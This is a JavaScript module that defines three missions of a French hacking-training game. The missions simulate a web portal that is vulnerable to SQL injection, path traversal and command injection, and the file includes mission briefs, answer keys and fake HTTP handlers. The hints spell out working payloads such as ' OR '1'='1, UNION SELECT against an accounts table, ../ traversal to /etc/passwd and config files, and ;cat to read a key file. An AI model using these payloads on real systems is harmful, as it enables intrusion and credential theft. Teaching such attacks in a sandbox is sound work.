// ACTE III — LE RELIQUAIRE · Injections : SQLi, traversée de chemin (LFI), injection de commande.
import { F, D, put, getNode, contentOf, b64enc } from './helpers.js';
import { makeCurl } from './helpers.js';

const node = (w, p) => getNode(w.root, p);
const read = (w, p) => { const n = node(w, p); return n ? contentOf(n, w) : ''; };
const low = (s) => (s || '').toLowerCase();

// ---------------------------------------------------------------------------
export const m7_faille = {
  id: 'a3m1', act: 3, title: 'ACTE III · La Faille',
  host: 'reliquaire', user: 'relais', cwd: '/home/relais',
  brief:
`RELIQUAIRE expose un portail web interne (http://reliquaire/). Le formulaire de
connexion fait confiance à ce qu'on lui envoie — erreur fatale. Fais parler la
base : contourne l'authentification, puis extrais la table des comptes.
Objectif : le mot de passe du compte « gardien », qui détient la clé du Sanctuaire.`,
  objectives: [
    { id: 'bypass', label: 'Contourner l’authentification du portail (injection SQL)', check: (w) => w.game.state.flags.authBypass },
    { id: 'dump', label: 'Extraire la table des comptes (UNION SELECT)', check: (w) => w.game.state.flags.dumped },
    { id: 'pw', label: 'Donner le mot de passe du compte gardien (valider <mdp>)',
      answer: { accept: ['cl3_du_sanctuaire', 'cl3du sanctuaire', 'cl3 du sanctuaire'], success: 'Mot de passe gardien capturé : cl3_du_sanctuaire.' } },
  ],
  hints: [
    "Teste le formulaire : « curl -d \"user=admin&pass=x\" http://reliquaire/login ». Puis injecte une condition toujours vraie dans le mot de passe.",
    "Contournement classique : pass = ' OR '1'='1  → « curl -d \"user=admin&pass=' OR '1'='1\" http://reliquaire/login ».",
    "Pour vider la table : « curl \"http://reliquaire/search?q=x' UNION SELECT user,pass FROM comptes-- \" ». Le mot de passe du gardien apparaît en clair.",
  ],
  setup(w, g) {
    put(w, '/var/www/portail/index.html', F('<h1>Portail RELIQUAIRE</h1><form action="/login" method="post">...</form>\n', { owner: 'www-data' }));
    const comptes = [
      { user: 'admin', pass: 'adm_1nterne' },
      { user: 'relais', pass: 'lune2019' },
      { user: 'gardien', pass: 'cl3_du_sanctuaire' },
    ];
    w.tools.curl = makeCurl([
      { host: 'reliquaire', path: '/', handle: () => '<h1>Portail RELIQUAIRE</h1><p>/login (POST user,pass) · /search?q=</p>\n' },
      { host: 'reliquaire', path: '/login', handle: (rel, p, S) => {
          const inj = low(p.pass || '');
          if (/'\s*or\s*'?1'?\s*=\s*'?1|'\s*or\s*1\s*=\s*1|or\s+1=1|--|#/.test(inj)) {
            g.state.flags.authBypass = true;
            return { body: 'HTTP/1.1 200 OK\n{ "auth":"ok", "role":"admin", "note":"Bienvenue admin. Astuce: /search?q= est aussi vulnérable (UNION)." }\n', trace: 3 };
          }
          if (p.user && p.pass) return 'HTTP/1.1 401 Unauthorized\n{ "auth":"fail" }\n';
          return 'HTTP/1.1 400 Bad Request\n';
        } },
      { host: 'reliquaire', path: '/search', handle: (rel, p, S) => {
          const q = low(p.q || '');
          if (/union\s+select/.test(q) && /comptes|users|pass/.test(q)) {
            g.state.flags.dumped = true;
            const rows = comptes.map((c) => `${c.user} | ${c.pass}`).join('\n');
            return { body: 'HTTP/1.1 200 OK\n-- résultat de la requête --\nuser | pass\n' + rows + '\n', trace: 4 };
          }
          if (q.includes("'")) return 'HTTP/1.1 500 Internal Server Error\nSQL syntax error near \'' + (p.q || '').slice(0, 12) + '\'\n';
          return 'HTTP/1.1 200 OK\naucun résultat pour « ' + (p.q || '') + ' »\n';
        } },
    ]);
  },
  noise: () => null,
};

// ---------------------------------------------------------------------------
export const m8_couloir = {
  id: 'a3m2', act: 3, title: 'ACTE III · Le Couloir',
  host: 'reliquaire', user: 'relais', cwd: '/home/relais',
  brief:
`Le portail a une page qui affiche des documents à partir d'un nom de fichier
passé en paramètre : /lire?doc=rapport.txt. Si elle ne filtre pas les « ../ »,
tu peux remonter l'arborescence et lire n'importe quel fichier du serveur —
y compris la configuration qui contient les identifiants de la base.`,
  objectives: [
    { id: 'lfi', label: 'Exploiter la traversée de chemin pour sortir du dossier web', check: (w) => w.game.state.flags.traversed },
    { id: 'conf', label: 'Lire le fichier de configuration caché du serveur', check: (w) => w.game.state.flags.readConf },
    { id: 'db', label: 'Donner l’identifiant DB trouvé dans la config (valider <user>)',
      answer: { accept: ['sanctum', 'db_sanctum', 'sanctum_admin'], success: 'Compte base de données : sanctum.' } },
  ],
  hints: [
    "Essaie d'abord normalement : « curl \"http://reliquaire/lire?doc=rapport.txt\" ».",
    "Remonte d'un cran à la fois avec ../ : « curl \"http://reliquaire/lire?doc=../../../../etc/passwd\" » confirme la faille.",
    "La config vit hors du web : « curl \"http://reliquaire/lire?doc=../../../srv/reliquaire/conf/db.conf\" ». L'identifiant est le champ « user ».",
  ],
  setup(w, g) {
    put(w, '/srv/reliquaire/conf/db.conf', F('[database]\nhost=127.0.0.1\nuser=sanctum\npassword=0ss3m3nts!\nname=cendres\n# clé sanctuaire côté gardien\n', { owner: 'root', mode: 0o600 }));
    const virtualFiles = {
      'rapport.txt': 'Rapport interne : livraisons vers le Sanctuaire chaque nuit.',
      'index.html': '<h1>Portail</h1>',
    };
    w.tools.curl = makeCurl([
      { host: 'reliquaire', path: '/lire', handle: (rel, p) => {
          let doc = p.doc || '';
          if (/\.\.\//.test(doc)) {
            g.state.flags.traversed = true;
            const target = '/' + doc.replace(/^(\.\.\/)+/, '').replace(/\.\.\//g, '');
            const guess = doc.includes('passwd') ? '/etc/passwd'
              : doc.includes('db.conf') ? '/srv/reliquaire/conf/db.conf'
              : doc.includes('shadow') ? '/etc/shadow' : target;
            const n = node(w, guess);
            if (n && n.type === 'file') {
              if (guess.includes('db.conf')) g.state.flags.readConf = true;
              return { body: contentOf(n, w), trace: 2 };
            }
            return 'HTTP/1.1 404 fichier hors zone introuvable: ' + doc + '\n';
          }
          if (virtualFiles[doc]) return virtualFiles[doc] + '\n';
          return 'HTTP/1.1 404 Not Found\n';
        } },
    ]);
  },
  noise: () => null,
};

// ---------------------------------------------------------------------------
export const m9_echo = {
  id: 'a3m3', act: 3, title: 'ACTE III · L’Écho',
  host: 'reliquaire', user: 'relais', cwd: '/home/relais',
  brief:
`Dernière faille du portail : un outil de diagnostic réseau qui exécute « ping »
sur l'hôte que tu fournis — en collant ton texte directement dans la commande
système. Enchaîne ta propre commande derrière la sienne pour exécuter ce que tu
veux sur le serveur, en tant que www-data. Récupère la clé du Gardien.`,
  objectives: [
    { id: 'rce', label: 'Obtenir l’exécution de commande via l’endpoint de diagnostic', check: (w) => w.game.state.flags.rce },
    { id: 'whoami', label: 'Confirmer sous quel compte tourne le serveur web', check: (w) => w.game.state.flags.rceWhoami },
    { id: 'key', label: 'Exfiltrer et donner la clé du Sanctuaire (valider <clé>)',
      answer: { accept: ['nyx-7a4e-sanctum', 'nyx7a4esanctum', 'nyx 7a4e sanctum'], success: 'Clé maître du Sanctuaire : NYX-7A4E-SANCTUM.' } },
  ],
  hints: [
    "L'endpoint : « curl \"http://reliquaire/diag?host=10.66.0.1\" ». Il lance ping sur ce que tu donnes.",
    "Injecte une 2e commande avec ; ou | : « curl \"http://reliquaire/diag?host=10.66.0.1;whoami\" ».",
    "Lis la clé : « curl \"http://reliquaire/diag?host=x;cat /srv/gardien/sanctuaire.key\" ».",
  ],
  setup(w, g) {
    put(w, '/srv/gardien/sanctuaire.key', F('NYX-7A4E-SANCTUM\n', { owner: 'www-data', mode: 0o640 }));
    const runInjected = (cmd) => {
      // mini-interpréteur : on gère whoami, id, cat <fichier>, ls
      const c = cmd.trim();
      if (/^whoami/.test(c)) { g.state.flags.rceWhoami = true; return 'www-data'; }
      if (/^id/.test(c)) { g.state.flags.rceWhoami = true; return 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'; }
      const cm = /^cat\s+(\S+)/.exec(c);
      if (cm) { const n = node(w, cm[1]); return n && n.type === 'file' ? contentOf(n, w).replace(/\n$/, '') : 'cat: ' + cm[1] + ': introuvable'; }
      const lm = /^ls\s*(\S*)/.exec(c);
      if (lm) { const n = node(w, lm[1] || '/srv/gardien'); return n && n.type === 'dir' ? Object.keys(n.children).join('  ') : ''; }
      return '';
    };
    w.tools.curl = makeCurl([
      { host: 'reliquaire', path: '/diag', handle: (rel, p) => {
          const host = p.host || '';
          const m = /[;|&]\s*(.+)$/s.exec(host);
          let body = `PING ${host.split(/[;|&]/)[0]} : 64 bytes, time=11.2 ms\n`;
          if (m) {
            g.state.flags.rce = true;
            const extra = runInjected(m[1]);
            body += extra + '\n';
            return { body, trace: 3 };
          }
          return body;
        } },
    ]);
  },
  noise: () => null,
};

export const act3 = [m7_faille, m8_couloir, m9_echo];
